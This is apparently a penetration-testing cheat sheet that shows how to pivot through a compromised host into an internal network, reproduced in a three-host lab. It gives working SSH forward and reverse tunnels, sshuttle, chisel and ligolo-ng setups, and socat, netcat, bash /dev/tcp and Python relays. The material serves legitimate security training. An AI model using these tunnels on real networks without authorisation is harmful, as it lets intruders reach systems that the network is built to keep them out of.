# Pivoting

{% hint style="info" %}
Reproduced in a lab with three hosts: attacker `10.77.1.5`, pivot `10.77.1.10` (second interface `10.77.2.10`) and an internal web server `10.77.2.20` that the attacker cannot reach directly. Every method was confirmed by fetching the internal page from the attacker. Versions: OpenSSH 9.2p1, chisel 1.12.0, ligolo-ng 0.9.2, socat, netcat-openbsd and sshuttle from Debian 12.
{% endhint %}

## SSH

```bash
#Local forward: attacker port 8081 -> internal host
ssh -f -N -L 8081:10.77.2.20:80 root@10.77.1.10
curl http://127.0.0.1:8081/

#Dynamic SOCKS proxy on the attacker
ssh -f -N -D 1080 root@10.77.1.10
curl --socks5-hostname 127.0.0.1:1080 http://10.77.2.20/

#One raw TCP connection through the pivot, no port opened anywhere
printf 'GET / HTTP/1.0\r\n\r\n' | ssh -W 10.77.2.20:80 root@10.77.1.10
```

### Reverse, when only the pivot can connect out

Run these on the pivot. The listening port appears on the attacker.

```bash
#Reverse port forward
ssh -f -N -R 8082:10.77.2.20:80 root@10.77.1.5
#On the attacker: curl http://127.0.0.1:8082/

#Reverse dynamic SOCKS: -R with only a port (OpenSSH 7.6+). No extra tool needed on the pivot
ssh -f -N -R 1081 root@10.77.1.5
#On the attacker: curl --socks5-hostname 127.0.0.1:1081 http://10.77.2.20/
```

### sshuttle

Routes a whole subnet through SSH. Needs root on the attacker and only Python on the pivot.

```bash
sshuttle -D -r root@10.77.1.10 10.77.2.0/24
curl http://10.77.2.20/
```

## Chisel

```bash
#Reverse SOCKS (pivot connects out). SOCKS listens on attacker 127.0.0.1:1080
chisel server -p 10000 --reverse                 #Attacker
chisel client 10.77.1.5:10000 R:socks            #Pivot
curl --socks5-hostname 127.0.0.1:1080 http://10.77.2.20/

#Reverse single port
chisel client 10.77.1.5:10000 R:8083:10.77.2.20:80   #Pivot
curl http://127.0.0.1:8083/                           #Attacker

#Forward SOCKS (attacker connects to the pivot)
chisel server -p 10001 --socks5                  #Pivot
chisel client 10.77.1.10:10001 1085:socks        #Attacker
curl --socks5-hostname 127.0.0.1:1085 http://10.77.2.20/
```

## Ligolo-ng

Gives the attacker a real route to the internal network (no SOCKS, tools work unmodified). Needs root on the attacker for the TUN interface.

```bash
#Attacker
ip tuntap add user root mode tun ligolo
ip link set ligolo up
ip route add 10.77.2.0/24 dev ligolo
proxy -selfcert -laddr 0.0.0.0:11601

#Pivot
agent -connect 10.77.1.5:11601 -ignore-cert

#Attacker, in the proxy console
session                      #Select the agent
tunnel_start --tun ligolo

curl http://10.77.2.20/
```

The first run of `proxy` asks `Enable Ligolo-ng WebUI? (y/N)` and writes `ligolo-ng.yaml` in the current directory. The console needs a real terminal: piping commands into it without a TTY did not work in the lab.

## Relays on the pivot without extra tools

When nothing can be uploaded. The attacker connects to a port on the pivot.

```bash
#socat
socat TCP4-LISTEN:8084,fork,reuseaddr TCP4:10.77.2.20:80

#netcat and a named pipe (one connection, then it exits)
mkfifo /tmp/f; nc -l -p 8085 < /tmp/f | nc 10.77.2.20 80 > /tmp/f

#Only one netcat for the listener, bash /dev/tcp for the outgoing side
mkfifo /tmp/f; nc -l -p 8086 < /tmp/f | (exec 3<>/dev/tcp/10.77.2.20/80; cat >&3 & cat <&3) > /tmp/f
```

```python
#Python 3 only, handles several connections: python3 relay.py
import socket,threading
def pipe(a,b):
    try:
        while (d:=a.recv(65535)): b.sendall(d)
    except Exception: pass
    finally: a.close(); b.close()
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(("0.0.0.0",8087)); s.listen()
while True:
    c,_=s.accept(); u=socket.create_connection(("10.77.2.20",80))
    threading.Thread(target=pipe,args=(c,u),daemon=True).start(); threading.Thread(target=pipe,args=(u,c),daemon=True).start()
```

```bash
#From the attacker, for any of the relays
curl http://10.77.1.10:8084/
```
